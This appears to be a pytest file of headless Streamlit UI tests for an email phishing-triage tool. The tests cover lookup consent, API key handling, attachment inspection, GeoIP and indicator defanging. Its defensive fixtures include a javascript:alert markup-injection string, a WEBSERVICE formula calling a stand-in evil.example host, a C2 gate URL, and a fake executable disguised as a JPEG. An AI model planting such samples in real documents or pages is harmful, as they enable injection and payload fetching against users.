"""Smoke test the Streamlit UI headlessly, including rendering a stored report."""
from pathlib import Path

import pytest
from streamlit.testing.v1 import AppTest

from config.settings import Settings
from database.repository import Repository
from engine.pipeline import analyze_eml
from tests import samples


APP = str(Path(__file__).resolve().parent.parent / "app.py")


@pytest.fixture()
def app_env(tmp_path, monkeypatch):
    monkeypatch.setenv("PHISHTRIAGE_DATA_DIR", str(tmp_path / "ud"))
    import streamlit as st
    st.cache_resource.clear()
    yield tmp_path / "ud"
    st.cache_resource.clear()


def test_app_loads_with_no_exceptions(app_env):
    at = AppTest.from_file(APP, default_timeout=30).run()
    assert not at.exception


def test_app_renders_stored_investigation_without_markup_injection(app_env):
    s = Settings(data_dir=app_env)
    repo = Repository(s)
    raw = samples.html_phish().replace(b"Verify your account", b"<b>**bold**</b> [x](javascript:alert(1))")
    res = analyze_eml(raw, "x.eml", s, repo)
    repo.close()
    at = AppTest.from_file(APP, default_timeout=30)
    at.session_state["current"] = res.reference
    at.run()
    assert not at.exception
    # email-derived text must go through st.text/st.code/dataframe, never markdown
    for md in at.markdown:
        assert "javascript:alert" not in md.value
    assert any("javascript:alert" in t.value for t in at.text)


def _phish_ref(app_env):
    s = Settings(data_dir=app_env)
    repo = Repository(s)
    res = analyze_eml(samples.html_phish(), "x.eml", s, repo)
    repo.close()
    return res.reference


def test_ui_shows_risk_banner_and_findings(app_env):
    ref = _phish_ref(app_env)
    at = AppTest.from_file(APP, default_timeout=30)
    at.session_state["current"] = ref
    at.run()
    assert not at.exception
    banners = [e.value for e in at.error] + [e.value for e in at.warning] + [e.value for e in at.success]
    assert any(b.startswith("Risk: ") and "Confidence:" in b for b in banners), banners


def test_ui_export_pdf_button_creates_file_and_download(app_env):
    ref = _phish_ref(app_env)
    at = AppTest.from_file(APP, default_timeout=30)
    at.session_state["current"] = ref
    at.run()
    at.button(key=f"gen_pdf_{ref}").click().run()
    assert not at.exception
    assert (app_env / "reports" / "PDF" / f"{ref}.pdf").exists()
    at.button(key=f"gen_pdf_red_{ref}").click().run()
    assert (app_env / "reports" / "PDF" / f"{ref}-redacted.pdf").exists()


def test_ui_settings_are_saved_and_applied(app_env):
    from config.user_config import load_user_config
    at = AppTest.from_file(APP, default_timeout=30).run()
    at.text_area[0].set_value("MX.Example.net\n\n  mx2.example.net ")
    at.text_area[1].set_value("acmecorp.com")
    next(b for b in at.button if b.label == "Save analysis settings").click().run()
    assert not at.exception
    cfg = load_user_config(app_env)
    assert cfg.trusted_authserv_ids == ["mx.example.net", "mx2.example.net"]
    assert cfg.own_domains == ["acmecorp.com"]
    assert cfg.dns_lookups_enabled is False           # network access stays opt-in


# ------------------------------------------------------------ enrichment UI
KEY = "UIKEY-1234567890ABC"


def _enrich_inv(app_env):
    from tests.builders import make
    s = Settings(data_dir=app_env)
    repo = Repository(s)
    raw = make([("From", "Billing <a@evil.example>"), ("To", "victim@corp.example"), ("Subject", "Invoice"),
                ("Received", "from x (x [8.8.4.4]) by mx.corp.example; Mon, 30 Nov 2026 09:00:00 +0000")],
               body="See https://login.evil.example/a?token=SECRET now")
    res = analyze_eml(raw, "x.eml", s, repo)
    return s, repo, res


def _enable_providers(app_env, names=("abuseipdb", "otx")):
    from config.secrets import SecretStore
    from config.user_config import UserConfig, save_user_config
    save_user_config(app_env, UserConfig(providers_enabled={n: True for n in names}))
    store = SecretStore(app_env, use_default_keyring=False)
    for n in names:
        store.set(n, KEY)


def test_enrichment_tab_without_providers_explains_how_to_enable(app_env):
    _, repo, res = _enrich_inv(app_env)
    repo.close()
    at = AppTest.from_file(APP, default_timeout=30)
    at.session_state["current"] = res.reference
    at.run()
    assert not at.exception
    assert any("No lookup providers are ready" in i.value for i in at.info)
    assert not [b for b in at.button if b.label == "Start lookups"]


def test_lookups_need_explicit_confirmation_and_disclose_what_is_sent(app_env):
    _, repo, res = _enrich_inv(app_env)
    _enable_providers(app_env)
    at = AppTest.from_file(APP, default_timeout=30)
    at.session_state["current"] = res.reference
    at.run()
    assert not at.exception
    start = at.button(key=f"start_{res.reference}")
    assert start.disabled                                        # cannot start without consent
    assert repo.latest_job(res.investigation_id) is None
    shown = " ".join(t.value for t in at.text)
    assert "AbuseIPDB: 1 lookup(s)" in shown and "AlienVault OTX:" in shown and "Never sent" in shown
    at.checkbox(key=f"consent_{res.reference}").check().run()
    at.button(key=f"start_{res.reference}").click().run()
    job = repo.latest_job(res.investigation_id)
    assert job and job["status"] == "pending"                    # worker is disabled in tests, so it just queues
    plan = repo.claim_next_job()["plan"]
    kinds = {i["indicator_type"] for i in plan["items"]}
    assert kinds == {"ip", "domain"} and plan["send_urls"] is False     # no URLs unless explicitly approved
    assert not any("corp.example" in i["indicator"] for i in plan["items"])


def test_urls_are_sent_only_when_the_checkbox_is_ticked(app_env):
    _, repo, res = _enrich_inv(app_env)
    _enable_providers(app_env, ("otx",))
    at = AppTest.from_file(APP, default_timeout=30)
    at.session_state["current"] = res.reference
    at.run()
    at.checkbox(key=f"urls_{res.reference}").check().run()
    assert any("Full URLs" in w.value for w in at.warning)
    at.checkbox(key=f"consent_{res.reference}").check().run()
    at.button(key=f"start_{res.reference}").click().run()
    plan = repo.claim_next_job()["plan"]
    assert plan["send_urls"] is True
    assert "https://login.evil.example/a?token=SECRET" in {i["indicator"] for i in plan["items"] if i["indicator_type"] == "url"}


def test_a_second_job_cannot_be_started_while_one_is_active(app_env):
    _, repo, res = _enrich_inv(app_env)
    _enable_providers(app_env, ("otx",))
    repo.create_job(res.investigation_id, {"items": [], "skipped": [], "send_urls": False})
    at = AppTest.from_file(APP, default_timeout=30)
    at.session_state["current"] = res.reference
    at.run()
    assert not at.exception
    assert at.button(key=f"start_{res.reference}").disabled


def test_provider_results_are_shown_defanged_with_their_verdicts(app_env):
    from integrations.base import Observation
    from engine.enrichment import reassess
    s, repo, res = _enrich_inv(app_env)
    repo.save_observations(res.investigation_id, [Observation("otx", "evil.example", "domain", "suspicious", detections=3).to_dict()])
    reassess(repo, s, res.investigation_id)
    at = AppTest.from_file(APP, default_timeout=30)
    at.session_state["current"] = res.reference
    at.run()
    assert not at.exception
    results = [d for d in shown(at) if "indicator (defanged)" in d.columns and "AlienVault OTX" in d.columns]
    assert results, "provider results table was not rendered"
    row = results[0].iloc[0]                                     # one row per indicator, one column per provider
    assert row["indicator (defanged)"] == "evil[.]example" and row["AlienVault OTX"] == "suspicious, 3 pulses"
    details = [d for d in shown(at) if "reference (defanged)" in d.columns]
    assert details and details[0].iloc[0]["provider"] == "AlienVault OTX"


# ------------------------------------------------------------- key handling
def test_saved_key_is_stored_cleared_from_the_page_and_never_displayed(app_env):
    from config.secrets import SecretStore
    at = AppTest.from_file(APP, default_timeout=30).run()
    at.text_input(key="key_abuseipdb").set_value(KEY)
    at.button(key="save_key_abuseipdb").click().run()
    assert not at.exception
    assert SecretStore(app_env, use_default_keyring=False).get("abuseipdb") == KEY
    assert at.text_input(key="key_abuseipdb").value == ""         # field emptied after saving
    shown = [e.value for group in (at.text, at.caption, at.markdown, at.code, at.success, at.error, at.info, at.warning) for e in group]
    assert not any(KEY in str(v) for v in shown)
    assert any("Key saved" in str(v) for v in shown)
    assert "stored" in " ".join(str(v) for v in shown)


def test_invalid_key_is_rejected_with_a_clear_message(app_env):
    at = AppTest.from_file(APP, default_timeout=30).run()
    at.text_input(key="key_otx").set_value("bad key with spaces")
    at.button(key="save_key_otx").click().run()
    assert any("does not look like an API key" in e.value for e in at.error)
    from config.secrets import SecretStore
    assert SecretStore(app_env, use_default_keyring=False).get("otx") is None


def test_enabling_a_provider_is_saved_but_keys_never_go_in_settings_json(app_env):
    from config.user_config import load_user_config
    _enable_providers(app_env, ("otx",))
    at = AppTest.from_file(APP, default_timeout=30).run()
    at.checkbox(key="en_abuseipdb").check().run()
    cfg = load_user_config(app_env)
    assert cfg.providers_enabled["abuseipdb"] is True
    assert KEY not in (app_env / "settings.json").read_text()


# ------------------------------------------------------ attachment inspection UI
def _zip_inv(app_env, inspect):
    import io as _io
    import zipfile as _zf
    from config.user_config import UserConfig
    from tests.builders import make
    buf = _io.BytesIO()
    with _zf.ZipFile(buf, "w", _zf.ZIP_DEFLATED) as z:
        z.writestr("readme.txt", "go to http://c2.evil.example/gate.php now")
        z.writestr("photo.jpg", b"MZ\x90\x00fake")
    raw = make([("From", "a@example.org"), ("Subject", "Puzzle")], body="x",
               attachments=[(buf.getvalue(), "application", "pdf", "Statement_Q3.pdf")])
    s = Settings(data_dir=app_env)
    repo = Repository(s)
    res = analyze_eml(raw, "x.eml", s, repo, user_config=UserConfig(inspect_attachments=inspect), isolate_inspection=False)
    repo.close()
    return res.reference


def test_ui_hints_that_inspection_is_off_for_zip_attachments(app_env):
    ref = _zip_inv(app_env, inspect=False)
    at = AppTest.from_file(APP, default_timeout=30)
    at.session_state["current"] = ref
    at.run()
    assert not at.exception
    assert any("Contents inspection is off" in i.value for i in at.info)


def test_ui_shows_archive_members_and_defanged_indicators(app_env):
    ref = _zip_inv(app_env, inspect=True)
    at = AppTest.from_file(APP, default_timeout=30)
    at.session_state["current"] = ref
    at.run()
    assert not at.exception
    assert not any("Contents inspection is off" in i.value for i in at.info)
    frames = shown(at)
    members = next(f for f in frames if "member" in f.columns and "script markers" in f.columns)
    assert set(members["member"]) == {"readme.txt", "photo.jpg"}
    assert "executable_or_script" in members.loc[members["member"] == "photo.jpg", "flags"].iloc[0]
    iocs = next(f for f in frames if list(f.columns) == ["type", "value"])
    assert "hxxp://c2[.]evil[.]example/gate.php" in set(iocs["value"])


def test_ui_inspection_switch_is_saved_and_off_by_default(app_env):
    from config.user_config import load_user_config
    at = AppTest.from_file(APP, default_timeout=30).run()
    box = next(c for c in at.checkbox if c.label == "Inspect the contents of PDF and ZIP-type attachments")
    assert box.value is False
    box.check()
    next(b for b in at.button if b.label == "Save analysis settings").click().run()
    assert not at.exception and load_user_config(app_env).inspect_attachments is True


# ------------------------------------------------------------------ IP Locator UI
def _fake_geoip(monkeypatch):
    import engine.ip_intelligence as ipi
    from tests.test_ip_intelligence import Factory
    real = ipi.GeoIP

    class FakeGeo(real):
        def __init__(self, city_db=None, asn_db=None, **kw):
            kw.pop("reader_factory", None)
            super().__init__(city_db, asn_db, reader_factory=Factory(), **kw)
    monkeypatch.setattr(ipi, "GeoIP", FakeGeo)


def _configure_geoip(app_env):
    from config.user_config import UserConfig, save_user_config
    save_user_config(app_env, UserConfig(geoip_city_db="C:/dbs/GeoLite2-City.mmdb", geoip_asn_db="C:/dbs/GeoLite2-ASN.mmdb"))


def _locate(at, value):
    at.text_input(key="iploc_value").set_value(value)
    at.button(key="iploc_go").click().run()
    return at


def _texts(at):
    return [e.value for g in (at.text, at.caption, at.info, at.warning, at.error, at.success) for e in g]


def test_locator_asks_for_an_address_instead_of_disabling_the_button(app_env):
    at = AppTest.from_file(APP, default_timeout=30).run()
    assert not at.button(key="iploc_go").disabled                # a disabled button can swallow the first click in a browser
    at.button(key="iploc_go").click().run()
    assert any("Enter an IP address first" in w.value for w in at.warning)


def test_locator_classifies_a_defanged_address_without_any_database(app_env):
    at = _locate(AppTest.from_file(APP, default_timeout=30).run(), "8[.]8[.]8[.]8")
    assert not at.exception
    assert any("No local GeoIP database is configured" in i.value for i in at.info)
    assert "Defanged: 8[.]8[.]8[.]8" in _texts(at)
    rows = next(d for d in shown(at) if list(d.columns) == ["field", "value"])
    assert dict(zip(rows["field"], rows["value"]))["ip"] == "8[.]8[.]8[.]8"      # IPs are defanged in tables


def test_locator_says_nothing_is_looked_up_for_private_addresses(app_env):
    at = _locate(AppTest.from_file(APP, default_timeout=30).run(), "10.1.2.3")
    assert any("not public" in i.value and "Nothing was looked up" in i.value for i in at.info)


def test_locator_rejects_bad_input_politely(app_env):
    at = _locate(AppTest.from_file(APP, default_timeout=30).run(), "http://evil.example/")
    assert not at.exception and any("valid IPv4 or IPv6" in e.value for e in at.error)


def test_locator_shows_country_and_as_but_not_coordinates_by_default(app_env, monkeypatch):
    _fake_geoip(monkeypatch)
    _configure_geoip(app_env)
    at = _locate(AppTest.from_file(APP, default_timeout=30).run(), "8.8.8.8")
    assert not at.exception
    visible = " ".join(str(v) for d in shown(at) for v in d.to_numpy().ravel())
    assert "Germany" in visible and "Example Hosting Ltd" in visible and "64500" in visible
    assert "latitude" not in visible and "60311" not in visible
    assert not any("approximate" in w.value for w in at.warning)          # the coordinates warning appears only on request


def test_locator_coordinates_need_an_explicit_checkbox(app_env, monkeypatch):
    _fake_geoip(monkeypatch)
    _configure_geoip(app_env)
    at = AppTest.from_file(APP, default_timeout=30).run()
    at.checkbox(key="iploc_precise").check()
    at = _locate(at, "8.8.8.8")
    visible = " ".join(str(v) for d in shown(at) for v in d.to_numpy().ravel())
    assert "latitude" in visible and "60311" in visible
    assert any("approximate" in w.value for w in at.warning)


def test_settings_reports_a_wrong_database_path_clearly_and_saves_it(app_env):
    from config.user_config import load_user_config
    at = AppTest.from_file(APP, default_timeout=30).run()
    at.text_input(key="geoip_city").set_value('"C:\\nowhere\\GeoLite2-City.mmdb"')
    at.button(key="geoip_save").click().run()
    assert not at.exception
    assert any("file not found: GeoLite2-City.mmdb" in e.value for e in at.error)
    assert load_user_config(app_env).geoip_city_db == "C:\\nowhere\\GeoLite2-City.mmdb"       # quotes stripped


def test_settings_confirms_a_working_database(app_env, monkeypatch):
    _fake_geoip(monkeypatch)
    at = AppTest.from_file(APP, default_timeout=30).run()
    at.text_input(key="geoip_city").set_value("C:/dbs/GeoLite2-City.mmdb")
    at.button(key="geoip_save").click().run()
    assert any("City database OK: GeoLite2-City.mmdb" in s.value and "built" in s.value for s in at.success)


def test_indicators_tab_shows_country_and_as_for_public_addresses(app_env, monkeypatch):
    from tests.builders import make
    from tests.test_ip_intelligence import Factory
    s = Settings(data_dir=app_env)
    repo = Repository(s)
    raw = make([("From", "a@example.org"), ("Subject", "x"),
                ("Received", "from mail.sender.example (mail.sender.example. [8.8.4.4]) by mx.corp.example; Mon, 25 Jan 2021 02:00:02 -0800")], body="hi")
    from config.user_config import UserConfig
    res = analyze_eml(raw, "g.eml", s, repo, user_config=UserConfig(geoip_city_db="C:/dbs/GeoLite2-City.mmdb", geoip_asn_db="C:/dbs/GeoLite2-ASN.mmdb"),
                      geoip_factory=Factory())
    repo.close()
    at = AppTest.from_file(APP, default_timeout=30)
    at.session_state["current"] = res.reference
    at.run()
    assert not at.exception
    tables = [d for d in shown(at) if "network (country / AS)" in d.columns]
    assert len(tables) == 3                                   # IP table and relay table, plus the IP Locator tab listing the open investigation
    assert all("DE / AS64500 Example Hosting Ltd" in set(t["network (country / AS)"]) for t in tables)


# ----------------------------------------------- Office inspection and lookup status in the UI
def _office_inv(app_env):
    from config.user_config import UserConfig
    from tests import office_fixtures as of
    from tests.builders import make
    book = of.xlsx(cells=["Region", of.b64(of.PS_PAYLOAD)], sheets=[("Data", "visible"), ("Payload", "veryHidden")],
                   formulas=['WEBSERVICE("http://evil.example/x")'], creator="Alex Example")
    raw = make([("From", "a@example.org"), ("Subject", "Book")], body="x", attachments=[(book, "application", "octet-stream", "book.xlsx")])
    s = Settings(data_dir=app_env)
    repo = Repository(s)
    res = analyze_eml(raw, "x.eml", s, repo, user_config=UserConfig(inspect_attachments=True), isolate_inspection=False)
    repo.close()
    return res.reference


def test_ui_shows_office_properties_sheets_formulas_and_decoded_payloads(app_env):
    ref = _office_inv(app_env)
    at = AppTest.from_file(APP, default_timeout=30)
    at.session_state["current"] = ref
    at.run()
    assert not at.exception
    texts = " ".join(t.value for t in at.text)
    assert "Very hidden sheets: Payload" in texts
    frames = shown(at)
    props = next(f for f in frames if list(f.columns) == ["property", "value"])
    assert "Alex Example" in set(props["value"])
    formulas = next(f for f in frames if "formula" in f.columns)
    assert "WEBSERVICE" in set(formulas["function"]) and "evil[.]example" in formulas["formula"].iloc[0]
    decoded = next(f for f in frames if "decoded type" in f.columns)
    assert decoded["decoded type"].iloc[0] == "text" and "download call" in decoded["script markers"].iloc[0]
    # The decoded text is shown for the analyst, but defanged; the raw form appears only in the Raw JSON tab.
    from engine.defang import defang_text
    from tests import office_fixtures as of
    codes = [c.value for c in at.code]
    assert defang_text(of.PS_PAYLOAD) in codes
    elsewhere = [str(e.value) for g in (at.text, at.caption, at.markdown) for e in g] + \
                [v for v in codes if not v.lstrip().startswith("{")] + \
                [str(v) for d in shown(at) for v in d.to_numpy().ravel()]
    assert not any(of.PS_PAYLOAD in x for x in elsewhere)


def test_assessment_states_whether_external_lookups_contributed(app_env):
    from engine.enrichment import reassess
    from integrations.base import Observation
    ref = _office_inv(app_env)
    at = AppTest.from_file(APP, default_timeout=30)
    at.session_state["current"] = ref
    at.run()
    assert any(t.value.startswith("External lookups: not run") for t in at.text)
    s = Settings(data_dir=app_env)
    repo = Repository(s)
    inv_id = repo.get_investigation_id(ref)
    repo.save_observations(inv_id, [Observation("otx", "evil.example", "domain", "suspicious", detections=2).to_dict()])
    reassess(repo, s, inv_id)
    repo.close()
    at = AppTest.from_file(APP, default_timeout=30)
    at.session_state["current"] = ref
    at.run()
    assert any(t.value.startswith("External lookups: 1 result(s) from otx; 1 with a usable verdict") for t in at.text)


def test_pdf_includes_office_findings_without_author_names_when_redacted(app_env):
    from pypdf import PdfReader
    from reports.exports import export_pdf
    ref = _office_inv(app_env)
    s = Settings(data_dir=app_env)
    repo = Repository(s)
    full = "".join("".join(p.extract_text().split()) for p in PdfReader(str(export_pdf(repo, s, ref))).pages)
    red = "".join("".join(p.extract_text().split()) for p in PdfReader(str(export_pdf(repo, s, ref, redacted=True))).pages)
    repo.close()
    assert "Veryhiddensheets:Payload" in full and "WEBSERVICE" in full and "AlexExample" in full and "Encodedcontentdecoded" in full
    assert "AlexExample" not in red and "Veryhiddensheets:Payload" in red
    assert "shortenedtotheirfirst16characters" in full and "FullvaluesareintheJSONexport" in full


# -------------------------------------- automatic IP locating for the open investigation
def _ip_inv(app_env, with_db):
    import io as _io
    import zipfile as _zf
    from config.user_config import UserConfig, save_user_config
    from tests.builders import make
    buf = _io.BytesIO()
    with _zf.ZipFile(buf, "w") as z:
        z.writestr("notes.txt", "beacon to 1.1.1.1 and 10.0.0.9")
    raw = make([("From", "a@example.org"), ("Subject", "x"),
                ("Received", "from mail.sender.example (mail.sender.example. [8.8.4.4]) by mx.corp.example; Mon, 25 Jan 2021 02:00:02 -0800"),
                ("Received", "from internal (internal [10.9.8.7]) by mail.sender.example; Mon, 25 Jan 2021 02:00:01 -0800")],
               body="hi", attachments=[(buf.getvalue(), "application", "zip", "n.zip")])
    s = Settings(data_dir=app_env)
    repo = Repository(s)
    res = analyze_eml(raw, "x.eml", s, repo, user_config=UserConfig(inspect_attachments=True), isolate_inspection=False)
    repo.close()
    if with_db:
        save_user_config(app_env, UserConfig(inspect_attachments=True, geoip_city_db="C:/dbs/GeoLite2-City.mmdb",
                                             geoip_asn_db="C:/dbs/GeoLite2-ASN.mmdb"))
    return res.reference


def _ip_tables(at):
    return [d for d in shown(at) if "approx. place" in d.columns]


def test_every_extracted_ip_is_listed_and_located_without_typing(app_env, monkeypatch):
    _fake_geoip(monkeypatch)
    ref = _ip_inv(app_env, with_db=True)
    at = AppTest.from_file(APP, default_timeout=30)
    at.session_state["current"] = ref
    at.run()
    assert not at.exception
    tables = _ip_tables(at)
    assert len(tables) == 2                                       # Indicators tab and IP Locator tab
    t = tables[0]
    rows = {r["ip (defanged)"]: r for _, r in t.iterrows()}
    assert set(rows) == {"8[.]8[.]4[.]4", "1[.]1[.]1[.]1", "10[.]9[.]8[.]7"}     # headers, relay hops, attachment contents
    assert rows["8[.]8[.]4[.]4"]["network (country / AS)"] == "DE / AS64500 Example Hosting Ltd"
    assert rows["1[.]1[.]1[.]1"]["approx. place"] == "Frankfurt, Hesse" and "inside attachment:1" in rows["1[.]1[.]1[.]1"]["found in"]
    assert rows["10[.]9[.]8[.]7"]["network (country / AS)"] == "" and "not a public address" in rows["10[.]9[.]8[.]7"]["note"]
    assert at.text_input(key="iploc_value").value in ("", None)   # nothing had to be typed


def test_without_a_database_the_table_still_classifies_and_explains(app_env):
    ref = _ip_inv(app_env, with_db=False)
    at = AppTest.from_file(APP, default_timeout=30)
    at.session_state["current"] = ref
    at.run()
    assert not at.exception
    t = _ip_tables(at)[0]
    assert set(t["scope"]) == {"public", "private or documentation range"}
    assert any("Add GeoLite2 City/ASN files in Settings" in c.value for c in at.caption)


def test_ip_locator_tab_prompts_when_no_investigation_is_open(app_env):
    at = AppTest.from_file(APP, default_timeout=30).run()
    assert any("listed and located here automatically" in i.value for i in at.info)
    assert _ip_tables(at) == []


def test_pdf_lists_every_extracted_ip_and_redacted_pdf_drops_private_ones(app_env, monkeypatch):
    from pypdf import PdfReader
    import reports.exports as ex
    from tests.test_ip_intelligence import Factory
    import engine.ip_intelligence as ipi
    real = ipi.GeoIP

    class FakeGeo(real):
        def __init__(self, city_db=None, asn_db=None, **kw):
            kw.pop("reader_factory", None)
            super().__init__(city_db, asn_db, reader_factory=Factory(), **kw)
    monkeypatch.setattr(ex, "GeoIP", FakeGeo)
    ref = _ip_inv(app_env, with_db=True)
    s = Settings(data_dir=app_env)
    repo = Repository(s)
    full = "".join("".join(p.extract_text().split()) for p in PdfReader(str(ex.export_pdf(repo, s, ref))).pages)
    red = "".join("".join(p.extract_text().split()) for p in PdfReader(str(ex.export_pdf(repo, s, ref, redacted=True))).pages)
    repo.close()
    assert "IPaddresses(locatedoffline" in full and "1[.]1[.]1[.]1" in full and "10[.]9[.]8[.]7" in full and "AS64500" in full
    assert "10[.]9[.]8[.]7" not in red and "8[.]8[.]4[.]4" in red


def shown(at):
    """Every table on the page as a viewer sees it: Markdown escapes and the inline-code marking are removed."""
    import re as _re
    out = []
    for el in list(at.dataframe) + list(at.table):
        df = el.value.copy()
        if el.type == "table":
            df = df.map(lambda v: _re.sub(r"\\([!-/:-@\[-`{-~])", r"\1", _re.sub(r"^`([^`]*)`$", r"\1", v))
                        if isinstance(v, str) else v)              # short values are shown as inline code
        out.append(df)
    return out
